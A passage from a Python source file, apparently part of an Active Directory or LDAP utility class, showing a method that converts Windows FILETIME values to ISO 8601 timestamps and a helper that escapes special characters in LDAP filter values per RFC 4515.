        Windows FILETIME is a 64-bit value representing the number of
        100-nanosecond intervals since January 1, 1601 (UTC).

        Args:
            filetime: Raw FILETIME integer value.

        Returns:
            ISO 8601 formatted timestamp string, or ``"N/A"`` on error.
        """
        try:
            epoch_ticks = filetime - _FILETIME_EPOCH_OFFSET
            if epoch_ticks < 0:
                return "N/A"
            ts = epoch_ticks / _TICKS_PER_SECOND
            return datetime.fromtimestamp(ts, tz=UTC).isoformat()
        except (OSError, ValueError, OverflowError):
            return "N/A"

    @staticmethod
    def _ldap_escape(value: str) -> str:
        """Escape special characters for safe use in LDAP filter values.

        Escapes characters per RFC 4515 section 3:
        ``*``, ``(``, ``)``, ``\\``, NUL.

        Args:
            value: Raw string to escape.

        Returns:
            LDAP-safe escaped string.
        """
        result: list[str] = []
        for char in value:
            if char == "\\":
                result.append("\\5c")
            elif char == "*":
                result.append("\\2a")
            elif char == "(":
                result.append("\\28")
            elif char == ")":
                result.append("\\29")
            elif char == "\x00":
                result.append("\\00")
            else:
                result.append(char)
        return "".join(result)
